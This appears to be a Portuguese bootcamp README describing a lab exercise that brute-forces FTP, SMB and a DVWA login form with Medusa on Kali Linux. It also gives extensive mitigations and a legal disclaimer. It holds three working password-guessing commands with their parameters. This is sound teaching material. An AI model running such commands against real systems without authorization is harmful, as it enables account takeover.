<div align="center">
<h1>Cibersegurança do Zero à prática</h1>
<a><img src="https://www.santander.pt/images/logo-santander.svg" alt="logo-santander" /></a>
<a><img src="https://assets.dio.me/VTgUqMiPAIgvsFdSvgSnVAB5lrqnNxY_N8h8LknnQys/f:webp/q:80/w:120/L2Fzc2V0cy9kaW9tZS9sb2dvLWZ1bGwuc3Zn" alt="logo-santander" /></a>
</div>

# Simulando Ataque de Brute Force de Senhas com Medusa no Kali Linux

## 🗎 Descrição

## ⫶☰ Sumário
- [Ataques com medusa](#ataques)
  - [FTP](#ftp)
  - [SMB](#smb)
  - [Formulário Web](#form)     
- [Mitigação](#mitigacao)
- [Aprendizados](#aprendizados)
- [Aviso Legal](#aviso-legal)

<a id="ataques"></a>
## 🗡 Ataques com Medusa

<a id="ftp"></a>
### 1. FTP
```bash
medusa -h <alvo> -u <user> -P rockyou.txt -M ftp
```

- `-h` → IP do alvo
- `-u` → usuário a ser testado (fixo)
- `-P` → wordlist de senhas
- `-M` → módulo do serviço (ftp)


<a id="smb"></a>
### 2. SMB
```bash
medusa -h <alvo> -u <user> -P rockyou.txt -M smbnt
```

- `-M smbnt` → módulo específico para autenticação SMB/NetBIOS (Windows)
- Pode ser combinado com `-U` (lista de usuários) em vez de `-u`, quando não se sabe o usuário exato

<a id="form"></a>
### 3. Formulário Web (DVWA):
```bash
medusa -h <alvo> -u <user> -P rockyou.txt -M http -m DIR:/dvwa/login.php -m FORM:"username=^USER^&password=^PASS^&Login=Login" -T 10
```

- `-M http` → módulo HTTP
- `-m DIR:` → caminho do formulário de login
- `-m FORM:` → define os campos do formulário, substituindo usuário e senha pelos marcadores `^USER^` e `^PASS^`
- `-T` → número de threads (conexões simultâneas)

<a id="mitigacao"></a>
## 🛡 Mitigação
Ataques de força bruta exploram senhas fracas e a ausência de limites de tentativas de login. Abaixo estão as principais medidas para reduzir esse risco.

### 1. Controle de tentativas de autenticação
- **Bloqueio temporário de conta** após um número definido de falhas consecutivas.
- **Rate limiting** e atraso progressivo (*backoff*) entre tentativas.
- **Fail2Ban** (ou similar) para banir automaticamente IPs com muitas falhas de login em serviços como SSH, FTP e SMB.

### 2. Políticas de senha
- Exigir senhas longas (mínimo de 12 caracteres) ou *passphrases*.
- Impedir o uso de senhas comuns e vazadas (comparação com listas como as do *Have I Been Pwned*).
- Eliminar senhas padrão de fábrica em contas e dispositivos.
- Incentivar o uso de gerenciadores de senha.

### 3. Autenticação forte
- Habilitar **MFA/2FA** sempre que possível.
- Em serviços como SSH, **desativar login por senha** (`PasswordAuthentication no`) e usar **chaves públicas**.
- Desativar login direto como `root` (`PermitRootLogin no`).

### 4. Redução da superfície de ataque
- Desativar serviços desnecessários e substituir protocolos inseguros (ex.: FTP/Telnet → SFTP/SSH).
- Restringir acesso por **firewall**, **VPN** e **lista de IPs permitidos**.
- Segmentar a rede para limitar a exposição de serviços críticos.
- Alterar a porta padrão pode reduzir ruído de varreduras automatizadas, mas **não substitui** as demais medidas.

### 5. Proteção em aplicações web
- Implementar **CAPTCHA** após tentativas falhas.
- Utilizar **WAF** com regras contra automação de login.
- Evitar mensagens que revelem se o usuário ou a senha está incorreto (usar mensagem genérica).

### 6. Monitoramento e detecção
- Centralizar e analisar logs de autenticação (ex.: `/var/log/auth.log`).
- Configurar alertas para picos de falhas de login, múltiplas tentativas a partir de um mesmo IP ou várias contas sendo testadas em sequência.
- Utilizar **IDS/IPS** (ex.: Snort, Suricata) e soluções de **SIEM** para correlação de eventos.

### 7. Resposta a incidentes
- Ter um plano documentado para bloqueio de origem, redefinição de credenciais comprometidas e comunicação aos envolvidos.
- Revisar periodicamente contas ativas e privilégios.

<a id="aprendizados"></a>
## 🕮 Aprendizados
- **Configuração de servidores:** aprendi a subir e configurar servidores FTP, SMB e Web (DVWA), criando serviços propositalmente vulneráveis em um ambiente isolado para testes.
- **Medusa:** adquiri conhecimento sobre o uso da ferramenta em ataques de força bruta, entendendo seus principais parâmetros, como alvo, usuários, wordlists e módulos de serviço, além de como interpretar os resultados obtidos.
- **Kali Linux:** aprendi a utilizar máquinas virtuais, a configurar a rede entre elas e a trabalhar com comandos do Linux e com as demais ferramentas disponíveis no ambiente do Kali.
- **Vulnerabilidades:** compreendi as falhas presentes nos servidores e serviços utilizados, como senhas fracas, credenciais padrão e ausência de limite de tentativas de login, e como corrigi-las.
- **Mitigação:** aprendi a identificar os rastros que um ataque de força bruta deixa nos logs e a aplicar medidas de proteção, como MFA, senhas fortes, bloqueio de contas, CAPTCHA e uso de ferramentas como o Fail2Ban.
- **Visão ofensiva e defensiva:** entendi que conhecer a perspectiva do atacante ajuda a construir defesas mais eficientes, e que a segurança depende de várias camadas combinadas, e não de uma única solução.

<a id="aviso-legal"></a>
## ⚠ Aviso Legal

Este projeto tem **finalidade exclusivamente educacional**, voltada ao estudo de segurança da informação e à conscientização sobre vulnerabilidades de autenticação.

- Todos os testes foram realizados em **ambiente isolado e controlado** (máquinas virtuais próprias, em rede interna/host-only), sem qualquer conexão com sistemas de terceiros.
- Os alvos utilizados (ex.: Metasploitable, DVWA) são **intencionalmente vulneráveis** e foram criados para esse tipo de prática.
- **Não utilize** as técnicas, comandos ou wordlists aqui apresentados contra sistemas, redes ou contas sem **autorização prévia, expressa e por escrito** do proprietário.
- O acesso não autorizado a dispositivos e sistemas é **crime** no Brasil, conforme o **Art. 154-A do Código Penal** (Lei nº 12.737/2012, com as alterações da Lei nº 14.155/2021), além de poder gerar responsabilização civil e violações à **LGPD** (Lei nº 13.709/2018).
- O autor **não se responsabiliza** por qualquer uso indevido do conteúdo deste repositório, nem por danos diretos ou indiretos decorrentes dele. A responsabilidade pelo uso é inteiramente de quem o executa.

Ao utilizar este material, você declara estar ciente e de acordo com os termos acima.

